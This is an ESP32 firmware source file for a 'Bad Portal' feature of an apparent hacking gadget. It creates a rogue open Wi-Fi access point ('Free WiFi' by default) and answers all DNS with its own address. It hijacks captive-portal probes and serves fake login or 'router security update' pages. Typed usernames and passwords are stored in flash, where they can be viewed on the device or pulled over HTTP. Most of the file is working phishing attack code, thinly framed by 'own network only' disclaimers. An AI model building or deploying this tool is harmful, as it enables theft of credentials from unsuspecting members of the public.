// DeepKit Bad Portal: open Wi-Fi access point with a captive login page.
// Captures submitted credentials to LittleFS for the owner's own testing.
// Only use this on networks and devices you own.  You are responsible.
#pragma once
#include "views.h"
#include <WiFi.h>
#include <WiFiUdp.h>
#include <WebServer.h>
#include <LittleFS.h>
#include <time.h>
#include <esp_wifi.h>
#include <esp_random.h>

static WiFiUDP portalDns;
static WebServer* portalWeb = nullptr;
static uint16_t portalHits = 0;
static char portalToken[7] = "000000";
static char portalSsid[24] = "Free WiFi";
static char portalPass[16] = "";
static int portalTemplate = 0;

static const char PORTAL_DIR[] = "/portal";
static const char PORTAL_FILE[] = "/portal/creds.txt";

static void portalEnsureDir() {
  if (!LittleFS.exists(PORTAL_DIR)) LittleFS.mkdir(PORTAL_DIR);
}

static void portalStamp(char* out, size_t n) {
  time_t t = time(nullptr);
  if (t > 1700000000) {
    struct tm tm; localtime_r(&t, &tm);
    strftime(out, n, "%Y-%m-%d %H:%M:%S", &tm);
  } else {
    snprintf(out, n, "uptime %lu s", (unsigned long)(millis() / 1000));
  }
}

static void portalSave(const String& user, const String& pass) {
  portalEnsureDir();
  char stamp[24]; portalStamp(stamp, sizeof stamp);
  File f = LittleFS.open(PORTAL_FILE, FILE_APPEND);
  if (f) {
    f.printf("%s | ssid=%s | user=%s | pass=%s\n", stamp, portalSsid, user.c_str(), pass.c_str());
    f.close();
  }
  portalHits++;
}

static String portalShell(const String& body) {
  String p;
  p.reserve(2600);
  p += F("<!doctype html><html><head><meta charset=utf-8>"
         "<meta name=viewport content='width=device-width,initial-scale=1'>"
         "<title>Wi-Fi Access</title><style>"
         "*{box-sizing:border-box}body{margin:0;min-height:100vh;display:flex;align-items:center;"
         "justify-content:center;background:radial-gradient(120% 120% at 50% 0%,#0d2036 0%,#050a13 70%);"
         "font-family:system-ui,-apple-system,Segoe UI,Roboto,sans-serif;color:#e8f4ff;padding:20px}"
         ".card{width:100%;max-width:380px;background:#0b1728;border:1px solid #1d3b5c;border-radius:18px;"
         "padding:26px 22px;box-shadow:0 24px 60px rgba(0,0,0,.55)}"
         ".paw{width:44px;height:44px;margin:0 auto 10px;display:block}"
         "h1{font-size:21px;margin:0 0 4px;text-align:center;letter-spacing:.5px}"
         ".sub{color:#7fa6c9;font-size:13px;text-align:center;margin:0 0 20px}"
         "label{display:block;font-size:12px;color:#8fb6d8;margin:12px 0 5px;text-transform:uppercase;letter-spacing:1px}"
         "input{width:100%;padding:12px 13px;border-radius:10px;border:1px solid #24466a;background:#08121f;"
         "color:#e8f4ff;font-size:15px;outline:none}input:focus{border-color:#5cc8ff;box-shadow:0 0 0 3px #5cc8ff22}"
         "button{width:100%;margin-top:18px;padding:13px;border:0;border-radius:10px;background:linear-gradient(180deg,#5cc8ff,#2f8fd8);"
         "color:#03111f;font-weight:700;font-size:15px;letter-spacing:.4px;cursor:pointer}"
         ".note{color:#5f86a8;font-size:11px;text-align:center;margin-top:16px;line-height:1.5}"
         "</style></head><body><div class=card>");
  p += body;
  p += F("<div class=note>DeepKit captive portal &middot; authorised testing only</div></div></body></html>");
  return p;
}

static String portalPage() {
  String ssid = portalSsid;
  String body;
  if (portalTemplate == 1) {
    body = F("<h1>Router Update</h1><p class=sub>");
    body += ssid;
    body += F(" requires a security update</p><form method=POST action=/login>"
              "<label>Router password</label><input name=pass type=password placeholder='Password' autofocus>"
              "<button>Install update</button></form>");
  } else if (portalTemplate == 2 && LittleFS.exists("/portal/index.html")) {
    File f = LittleFS.open("/portal/index.html", "r");
    body = f ? f.readString() : String();
    if (f) f.close();
    if (body.length() > 8192) body = body.substring(0, 8192);
    body.replace("{{SSID}}", ssid);
  } else {
    body = F("<h1>Wi-Fi Access</h1><p class=sub>Sign in to continue to ");
    body += ssid;
    body += F("</p><form method=POST action=/login>"
              "<label>Email or username</label><input name=user placeholder='you@example.com' autofocus>"
              "<label>Password</label><input name=pass type=password placeholder='Password'>"
              "<button>Connect</button></form>");
  }
  return portalShell(body);
}

static String portalDonePage() {
  return portalShell(F("<h1>Connected</h1><p class=sub>You can close this window.</p>"));
}

// Minimal DNS server: every A query resolves to the AP address.
static void portalDnsLoop() {
  int len = portalDns.parsePacket();
  if (len < 12) return;
  uint8_t q[512];
  int n = portalDns.read(q, sizeof q);
  if (n < 12) return;
  uint8_t resp[512];
  int p = dk::dnsBuildResponse(q, n, resp, sizeof resp);
  if (p <= 0) return;
  portalDns.beginPacket(portalDns.remoteIP(), portalDns.remotePort());
  portalDns.write(resp, p);
  portalDns.endPacket();
}

static void portalRedirect() {
  portalWeb->sendHeader("Location", "http://192.168.4.1/", true);
  portalWeb->send(302, "text/plain", "");
}

static void portalStartWeb() {
  portalWeb = new WebServer(80);
  portalWeb->on("/", [] { portalWeb->send(200, "text/html", portalPage()); });
  portalWeb->on("/login", [] {
    String u = portalWeb->arg("user");
    if (!u.length()) u = portalWeb->arg("email");
    if (!u.length()) u = portalWeb->arg("username");
    String p = portalWeb->arg("pass");
    if (!p.length()) p = portalWeb->arg("password");
    if (u.length() || p.length()) portalSave(u, p);
    portalWeb->send(200, "text/html", portalDonePage());
  });
  // Captive-portal probes
  const char* probes[] = {"/generate_204", "/gen_204", "/hotspot-detect.html", "/connecttest.txt",
                          "/ncsi.txt", "/redirect", "/canonical.html", "/success.txt"};
  for (auto path : probes) portalWeb->on(path, portalRedirect);
  portalWeb->on("/creds", [] {
    if (portalWeb->arg("k") != portalToken) { portalWeb->send(403, "text/plain", "forbidden"); return; }
    File f = LittleFS.open(PORTAL_FILE, "r");
    String out = f ? f.readString() : String("no captures\n");
    if (f) f.close();
    portalWeb->send(200, "text/plain", out);
  });
  portalWeb->on("/clear", [] {
    if (portalWeb->arg("k") != portalToken) { portalWeb->send(403, "text/plain", "forbidden"); return; }
    LittleFS.remove(PORTAL_FILE);
    portalHits = 0;
    portalWeb->send(200, "text/plain", "cleared");
  });
  portalWeb->onNotFound(portalRedirect);
  portalWeb->begin();
}

static void portalStop() {
  if (portalWeb) { portalWeb->stop(); delete portalWeb; portalWeb = nullptr; }
  portalDns.stop();
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
}

static void badPortalRun() {
  portalEnsureDir();
  portalHits = 0;
  snprintf(portalToken, sizeof portalToken, "%06lu", (unsigned long)(esp_random() % 1000000));
  WiFi.mode(WIFI_AP);
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  if (portalPass[0]) WiFi.softAP(portalSsid, portalPass);
  else WiFi.softAP(portalSsid);            // open network
  delay(120);
  portalDns.begin(53);
  portalStartWeb();

  waitRelease();
  uint32_t lastDraw = 0;
  while (true) {
    Key k = readKey();
    keepAwake();
    if (k == KeyBack || k == KeyOk) break;
    portalDnsLoop();
    portalWeb->handleClient();
    if (millis() - lastDraw > 250) {
      lastDraw = millis();
      cv.clear();
      cv.setFont(FontPrimary);
      cv.drawStr(2, 11, "Bad Portal");
      drawMenuBattery(103, 2, true);
      cv.setFont(FontSecondary);
      char b[40];
      snprintf(b, sizeof b, T("AP: %s", "AP: %s"), portalSsid);
      cv.drawStr(2, 24, el_fit(b, 120).c_str());
      snprintf(b, sizeof b, T("Clients: %d", "Geraete: %d"), WiFi.softAPgetStationNum());
      cv.drawStr(2, 34, b);
      snprintf(b, sizeof b, T("Captured: %u", "Erfasst: %u"), (unsigned)portalHits);
      cv.drawStr(2, 44, b);
      cv.drawStr(2, 54, "192.168.4.1");
      el_button_center(T("Stop", "Stopp"));
      cv.flush();
    }
    delay(2);
  }
  portalStop();
}

static void portalViewCaptures() {
  portalEnsureDir();
  std::vector<String> lines;
  File f = LittleFS.open(PORTAL_FILE, "r");
  if (f) {
    while (f.available()) {
      String l = f.readStringUntil('\n');
      l.trim();
      if (l.length()) lines.push_back(l);
    }
    f.close();
  }
  if (lines.empty()) { popup(T("No captures", "Keine Daten"), T("Nothing submitted yet.", "Noch nichts gesendet."), nullptr, 0, 0, 1800); return; }
  if (lines.size() > 40) lines.erase(lines.begin(), lines.end() - 40);
  int sel = 0;
  while (true) {
    sel = submenu(T("Captured", "Erfasst"), lines, sel);
    if (sel < 0) return;
    popup(T("Entry", "Eintrag"), lines[sel].c_str(), nullptr, 0, 0, 6000);
  }
}

static void portalConfig() {
  int sel = 0;
  while (true) {
    sel = submenu(T("Portal config", "Portal-Konfig"), {
      String(T("Page: ", "Seite: ")) + (portalTemplate == 0 ? T("Wi-Fi login", "WLAN-Login") : portalTemplate == 1 ? T("Router update", "Router-Update") : T("Custom HTML", "Eigenes HTML")),
      String(T("SSID: ", "SSID: ")) + portalSsid,
      String(T("Security: ", "Sicherheit: ")) + (portalPass[0] ? "WPA2" : T("Open", "Offen")),
    }, sel);
    if (sel < 0) { settingsSave(); return; }
    if (sel == 0) portalTemplate = (portalTemplate + 1) % 3;
    if (sel == 1) { char b[24]; strlcpy(b, portalSsid, sizeof b); if (textInput(T("AP name", "AP-Name"), b, 20)) strlcpy(portalSsid, b, sizeof portalSsid); }
    if (sel == 2) {
      if (portalPass[0]) portalPass[0] = 0;
      else { char b[16] = "deepkit123"; if (textInput(T("AP password", "AP-Passwort"), b, 12)) strlcpy(portalPass, b, sizeof portalPass); }
    }
  }
}

static void appBadPortal() {
  portalEnsureDir();
  int sel = 0;
  while (true) {
    sel = submenu("Bad Portal", {
      T("Start portal", "Portal starten"),
      T("View captures", "Daten ansehen"),
      T("Config", "Konfig"),
      T("Clear captures", "Daten loeschen"),
    }, sel);
    if (sel < 0) return;
    if (sel == 0) {
      if (dialogYesNo(T("Bad Portal", "Bad Portal"),
                      T("Creates a fake Wi-Fi\nlogin page and records\nwhat is typed.\n\nOnly use on your own\nnetwork and devices.\nYou are responsible.",
                        "Erstellt eine Fake-WLAN-\nLoginseite und speichert\nEingaben.\n\nNur im eigenen Netz und\nan eigenen Geraeten nutzen.\nDu bist verantwortlich."),
                      T("Cancel", "Abbrechen"), T("Start", "Start"))) badPortalRun();
    }
    if (sel == 1) portalViewCaptures();
    if (sel == 2) portalConfig();
    if (sel == 3 && dialogYesNo(T("Clear captures?", "Daten loeschen?"), T("Delete all captured entries.", "Alle Eintraege loeschen."), T("Cancel", "Abbrechen"), T("Delete", "Loeschen"))) {
      LittleFS.remove(PORTAL_FILE); portalHits = 0;
      popup(T("Done", "Fertig"), T("Cleared", "Geloescht"));
    }
  }
}
